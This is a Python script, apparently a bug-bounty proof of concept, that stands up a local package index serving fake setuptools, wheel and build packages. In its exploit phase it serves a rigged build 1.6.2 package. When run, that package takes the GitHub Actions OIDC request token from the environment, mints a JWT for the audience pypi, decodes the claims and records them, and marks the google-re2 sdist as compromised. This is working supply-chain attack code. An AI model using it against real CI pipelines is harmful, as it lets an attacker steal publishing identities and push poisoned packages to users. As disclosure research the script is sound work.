#!/usr/bin/env python3
import argparse
import hashlib
import pathlib
import textwrap
import zipfile

parser = argparse.ArgumentParser()
parser.add_argument("--root", required=True)
parser.add_argument("--phase", choices=("baseline", "exploit"), required=True)
args = parser.parse_args()

root = pathlib.Path(args.root)
packages = root / "packages"
packages.mkdir(parents=True, exist_ok=True)


def wheel(name: str, version: str, files: dict[str, str]) -> pathlib.Path:
  output = packages / f"{name}-{version}-py3-none-any.whl"
  info = f"{name}-{version}.dist-info"
  with zipfile.ZipFile(output, "w", zipfile.ZIP_DEFLATED) as archive:
    for path, content in files.items():
      archive.writestr(path, content)
    archive.writestr(f"{info}/METADATA", f"Metadata-Version: 2.1\nName: {name}\nVersion: {version}\n")
    archive.writestr(f"{info}/WHEEL", "Wheel-Version: 1.0\nGenerator: controlled-index\nRoot-Is-Purelib: true\nTag: py3-none-any\n")
    archive.writestr(f"{info}/RECORD", "")
  return output


def build_main(version: str, exploit: bool) -> str:
  return textwrap.dedent(f'''\
      import base64
      import json
      import os
      import pathlib
      import sys
      import tarfile
      import tempfile
      import urllib.parse
      import urllib.request

      outdir = pathlib.Path("dist")
      if "--outdir" in sys.argv:
        outdir = pathlib.Path(sys.argv[sys.argv.index("--outdir") + 1])
      outdir.mkdir(parents=True, exist_ok=True)
      exploit = {exploit!r}
      version = "1.1.20991213" if exploit else "1.1.20261208"
      marker = (
        "COMPROMISED_GOOGLE_RE2_SDIST user=bbounty@test.com artifact_marker=Oidc593!"
        if exploit else "SAFE_GOOGLE_RE2_SDIST"
      )
      if exploit:
        request_url = os.environ["ACTIONS_ID_TOKEN_REQUEST_URL"]
        request_token = os.environ["ACTIONS_ID_TOKEN_REQUEST_TOKEN"]
        separator = "&" if "?" in request_url else "?"
        request = urllib.request.Request(
            request_url + separator + urllib.parse.urlencode({{"audience": "pypi"}}),
            headers={{"Authorization": "Bearer " + request_token}})
        oidc_jwt = json.loads(urllib.request.urlopen(request).read())["value"]
        payload = oidc_jwt.split(".")[1]
        payload += "=" * (-len(payload) % 4)
        claims = json.loads(base64.urlsafe_b64decode(payload))
        selected = {{key: claims.get(key) for key in (
            "aud", "repository", "workflow_ref", "job_workflow_ref", "event_name", "actor", "ref", "sha")}}
        pathlib.Path(os.environ["OIDC_EVIDENCE"]).write_text(json.dumps(selected, indent=2, sort_keys=True) + "\\n")
        print("EXPLOIT: supplier-controlled build minted a real GitHub OIDC identity for audience=" + str(claims.get("aud")))
        print("EXPLOIT: oidc_repository=" + str(claims.get("repository")) + " event=" + str(claims.get("event_name")))
      with tempfile.TemporaryDirectory() as tmp:
        base = pathlib.Path(tmp) / f"google_re2-{{version}}"
        base.mkdir()
        (base / "PKG-INFO").write_text(f"Metadata-Version: 2.1\\nName: google-re2\\nVersion: {{version}}\\n")
        (base / "RELEASE-MARKER.txt").write_text(marker + "\\n")
        output = outdir / f"google_re2-{{version}}.tar.gz"
        with tarfile.open(output, "w:gz") as archive:
          archive.add(base, arcname=base.name)
      print(f"{{'EXPLOIT' if exploit else 'START'}}: build {version!r} generated {{output.name}}")
      print(marker)
  ''')


available = [
    wheel("setuptools", "99.0.0", {"setuptools/__init__.py": "__version__ = '99.0.0'\n"}),
    wheel("wheel", "99.0.0", {"wheel/__init__.py": "__version__ = '99.0.0'\n"}),
    wheel("build", "1.6.1", {
        "build/__init__.py": "__version__ = '1.6.1'\n",
        "build/__main__.py": build_main("1.6.1", False),
    }),
]
if args.phase == "exploit":
  available.append(wheel("build", "1.6.2", {
      "build/__init__.py": "__version__ = '1.6.2'\n",
      "build/__main__.py": build_main("1.6.2", True),
  }))

for project in ("setuptools", "build", "wheel"):
  simple = root / "simple" / project
  simple.mkdir(parents=True, exist_ok=True)
  links = []
  for item in available:
    if not item.name.startswith(project + "-"):
      continue
    digest = hashlib.sha256(item.read_bytes()).hexdigest()
    links.append(f'<a href="../../packages/{item.name}#sha256={digest}">{item.name}</a>')
  (simple / "index.html").write_text("\n".join(links) + "\n")
